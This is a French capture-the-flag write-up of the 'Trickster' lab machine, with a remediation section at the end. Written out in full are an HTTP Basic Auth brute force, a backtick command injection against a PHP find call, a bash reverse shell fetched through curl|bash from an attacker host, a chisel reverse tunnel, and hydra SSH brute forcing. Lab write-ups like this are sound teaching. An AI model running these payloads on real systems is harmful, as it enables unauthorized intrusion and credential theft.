# Trickster

- **Catégorie :** cracking
- **Difficulté :** hard (1999 pts)
- **Cible :** `10.10.0.13` (trickster, hostname `jotunheim`)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

> Thème : *Loki*, dieu de la malice - série Disney+. Le realm HTTP (« or a version of
> me 🐈 » → 🐊 **Alligator Loki**), le hostname **Jotunheim** (royaume des géants de
> glace, foyer de Loki) et surtout **trois fichiers-leurres** qui se moquent de
> l'attaquant : tout le challenge est un troll en règle, fidèle au personnage.

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  80 (Apache, Basic Auth) + 445 (Samba)
  └─> SMB anonyme  →  users loki / alligator  +  share "Administrator"
        └─> root-passwd.txt  =  BAIT (base32→base64→hex→base32→hex → "not that easy")
              └─> ffuf sur header Authorization pré-encodé  →  alligator / princess101
                    └─> /assets/php/search.php  →  find "*$target*"  →  injection commande (backticks)
                          └─> reverse shell (script hébergé + curl|bash)  →  www-data
                                └─> super_duper_hint.txt : "sshallow" (SSH loopback + mdp faible)
                                      └─> tunnel chisel reverse  →  hydra ssh loki  →  iloveu
                                            └─> ssh loki  →  user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Énumération SMB anonyme (`enum4linux-ng` : users, shares, null session)
- Analyse d'un leurre d'encodage imbriqué (base32/base64/hex en cascade)
- **Brute-force HTTP Basic Auth optimisé** : pré-encodage du header `Authorization` + `ffuf`
- **Injection de commande** dans un `find` (contournement d'un filtre côté client)
- Reverse shell via script hébergé (contournement des caractères interdits `$`/`&`)
- Analyse de configuration (`search.php`, `.htpasswd`, hints)
- **Pivot par service filtré** : SSH bindé accessible via tunnel
- **Tunnel reverse** (`chisel`) pour brute-forcer un SSH loopback
- Brute-force SSH ciblé (`hydra`)

## Outils utilisés

`nmap`, `enum4linux-ng`, `smbclient`, `base32`/`base64`/`xxd`, `curl`, `ffuf`, `python3`,
`nc`, `chisel`, `hydra`, `ssh`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -p- -T4 10.10.0.13
```

```
PORT    STATE SERVICE     VERSION
80/tcp  open  http        Apache httpd 2.4.68 (Debian)
|_http-title: 401 Unauthorized
|_http-auth: Basic realm="Secret search system, begone if not me (or a version of me 🐊)"
445/tcp open  netbios-ssn Samba smbd 4
```

**Analyse :** deux services. Le port 80 est protégé par une **HTTP Basic Auth** dont le
realm est un indice : *« begone if not me (or a version of me 🐊) »* → l'utilisateur
attendu est **Loki**, et le 🐊 désigne **Alligator Loki**. Le port 445 (Samba) est notre
première source de renseignement gratuite. **Pas de SSH visible** (retenir : nmap `-p-`
ne voit que 80/445).

---

## 2. Énumération SMB anonyme

```bash
enum4linux-ng -A 10.10.0.13
```

Points clés :
- **Null session autorisée** (`username '' password ''`)
- **Hostname : `JOTUNHEIM`** (thème Loki)
- **2 utilisateurs** : `loki` (uid 1000) et `alligator` (uid 1001) → confirment les cibles
- **Politique de mots de passe faible** : longueur mini **5**, **pas de complexité**
- Un partage **`Administrator` (Disk)** accessible en anonyme (`Mapping: OK, Listing: OK`)

```bash
smbclient //10.10.0.13/Administrator -N -c 'get root-passwd.txt'
```

---

## 3. Le premier troll - `root-passwd.txt`

Le fichier ressemble à un secret encodé. Il s'agit en réalité d'un **empilement
d'encodages** (Loki qui se moque) :

```bash
cat root-passwd.txt | base32 -d | base64 -d | xxd -r -p | base32 -d | xxd -r -p
```

```
You really thought that would be that easy ?
```

**Leurre confirmé.** On abandonne cette piste (comme le seront `important-data.txt` et
`loki-passwd.txt` plus tard).

---

## 4. Cracking de la Basic Auth - `ffuf` sur le header Authorization

`hydra http-get` est **trop lent** (~6 400 essais/min → ~75 h pour rockyou) : chaque essai
refait toute la poignée de main 401. L'astuce : **pré-calculer `base64("user:password")`**
pour chaque mot de passe et **envoyer directement** le header `Authorization: Basic …`.
Une requête = un essai, en keep-alive, 100 threads → plusieurs milliers/s.

```bash
# génération de la wordlist d'auth pré-encodée
python3 -c "
import base64
for line in open('/usr/share/wordlists/rockyou.txt','rb'):
    p = line.rstrip(b'\n')
    print(base64.b64encode(b'alligator:'+p).decode())
" > auth_alligator.txt

# brute via le header (on ne garde que les 200)
ffuf -w auth_alligator.txt -u http://10.10.0.13/ \
     -H "Authorization: Basic FUZZ" -mc 200 -t 100
```

```
YWxsaWdhdG9yOnByaW5jZXNzMTAx [Status: 200, Size: 662]
```

```bash
echo 'YWxsaWdhdG9yOnByaW5jZXNzMTAx' | base64 -d
# alligator:princess101
```

**Identifiants : `alligator / princess101`** (trouvés en ~2 s). Pattern à retenir :
**mot + 3 chiffres**.

---

## 5. Le "Search System" - injection de commande

Une fois authentifié, la page est un moteur de recherche piloté par du JS obfusqué.
`submit.js` révèle l'endpoint : `POST /assets/php/search.php`, corps `{"target":"…"}`.
Le JS applique un filtre `replace(/[^a-zA-Z0-9. ]|exec/gi,'')` - mais **côté client
uniquement**, donc contournable en `curl` direct.

Helper de test :

```bash
search(){ curl -s -u alligator:princess101 http://10.10.0.13/assets/php/search.php \
  -H 'Content-Type: text/plain' --data-raw "{\"target\":\"$1\"}"; echo; }
```

La recherche renvoie les **noms de fichiers contenant** la chaîne (`search '*'` → tous).
Source récupéré plus tard depuis le shell :

```php
$query = exec("find ../../../files/* -iname \"*$target->target*\" | xargs");
if (strpos($target->target,"&") !== false || strpos($target->target,"$") !== false){
    echo json_encode(["Invalid Character"]); exit();   // seul filtre serveur
}
```

**Test out-of-band** (listener HTTP + payloads) pour trouver la primitive qui exécute :

```bash
python3 -m http.server 8000      # dans un 2e terminal
search "x\`curl http://$KALI:8000/backtick\`"   # → callback reçu !
```

| Payload | Résultat |
|---|---|
| `` `curl…` `` (backtick) | **exécuté** ✅ |
| `$(…)` / `&&` | `Invalid Character` (`$` et `&` filtrés serveur) |
| `; \| -exec` | acceptés mais non exécutés (avalés par `find`) |

→ **Injection de commande via backticks**, avec `$` et `&` interdits.

---

## 6. Reverse shell (contournement du filtre)

Le reverse shell bash classique utilise `&` (interdit). Parade : **héberger le script**
(le fichier servi ne traverse pas le filtre) et le récupérer via un backtick propre.

```bash
# Kali
echo "bash -i >& /dev/tcp/$KALI/4444 0>&1" > ~/s.sh
nc -lvnp 4444

# Injection (le payload ne contient ni $ ni &)
search "x\`curl -s http://$KALI:8000/s.sh|bash\`"
```

Callback obtenu → `uid=33(www-data)`. Stabilisation :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl+Z → stty raw -echo; fg
export TERM=xterm-256color
stty rows <L> cols <C>     # dimensions réelles (stty size côté Kali) → fini le wrapping
```

Les 3 fichiers de `/var/www/files/` sont des **leurres** (« you will not find me »,
« how cute of you to think that will work »).

---

## 7. Le hint décisif - SSH "sshallow"

```bash
grep -riE 'loki|passwd|password' /var/www /etc /opt 2>/dev/null
# /var/www/html/super_duper_hint.txt :
#  "...when you think a service is closed, there is always a way to access it from elsewhere."
#  "...we aren't very secured with password, you could say we are very sshallow"
```

Double message :
1. **SSH n'est pas fermé** - juste **filtré en entrée** ; il **écoute en loopback**.
2. **« sshallow »** = *shallow* (mot de passe **faible**) + **ssh** → brute-force ciblé.

```bash
ss -tlnp     # confirme 127.0.0.1:22 (SSH local, pare-feu bloque l'entrant)
```

---

## 8. Tunnel reverse + brute-force SSH

Le pare-feu bloque l'**entrant** mais autorise le **sortant** (le reverse shell est sorti).
On monte un **tunnel chisel reverse** pour ramener le SSH loopback vers Kali :

```bash
# Kali
chisel server -p 9001 --reverse
cp $(which chisel) ~/chisel            # servi par http.server:8000

# Cible (www-data)
curl -s http://$KALI:8000/chisel -o /tmp/.c && chmod +x /tmp/.c
/tmp/.c client $KALI:9001 R:2222:127.0.0.1:22 &

# Kali : le port 2222 pointe sur le SSH de la cible
hydra -l loki -P /usr/share/wordlists/rockyou.txt -f ssh://127.0.0.1:2222 -t 4
```

```
[2222][ssh] host: 127.0.0.1   login: loki   password: iloveu
```

**Mot de passe SSH de loki : `iloveu`** (bien *shallow*, top rockyou).

---

## 9. Récupération du flag

```bash
ssh loki@127.0.0.1 -p 2222      # iloveu
cat ~/user.txt
```

```
EPI{********}
```

*« Love is truly a dagger »* - réplique de Loki. 🏁 **Challenge validé (user).**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais autoriser la session SMB anonyme / null session** : elle a livré la liste
  des utilisateurs (`loki`, `alligator`) et un partage en lecture → moitié du travail fait.
- **Politique de mots de passe robuste** : longueur mini 5 sans complexité + mots de passe
  triviaux (`princess101`, `iloveu`) = brute-force immédiat. Exiger longueur/entropie et
  interdire les mots de passe de `rockyou`.
- **Ne pas exposer le format/faiblesse des mots de passe** : le hint « sshallow » indique
  directement qu'un brute-force SSH aboutira.
- **Filtrer les entrées côté serveur, pas côté client** : le filtre `replace()` en JS est
  cosmétique. Ici le back-end ne bloque que `$` et `&` → l'injection par backticks passe.
- **Ne jamais construire une commande shell avec une entrée utilisateur** (`exec("find … $target …")`) :
  utiliser des API sûres (`glob()`, `scandir()` en PHP) ou une liste blanche stricte ;
  échapper via `escapeshellarg()` au strict minimum.
- **Cloisonner le compte web** : `www-data` ne devrait pas pouvoir lire les hints/configs
  ni atteindre le SSH interne.
- **Un pare-feu ne remplace pas le durcissement d'un service** : SSH « filtré en entrée »
  reste exploitable dès qu'on a un pied sur la machine (tunnel sortant) et un mot de passe
  faible. Restreindre par clés, désactiver l'auth par mot de passe, `AllowUsers`.
- **Surveiller les connexions sortantes anormales** (reverse shell, tunnels chisel) :
  un `www-data` qui initie une connexion sortante est un signal d'alerte.
```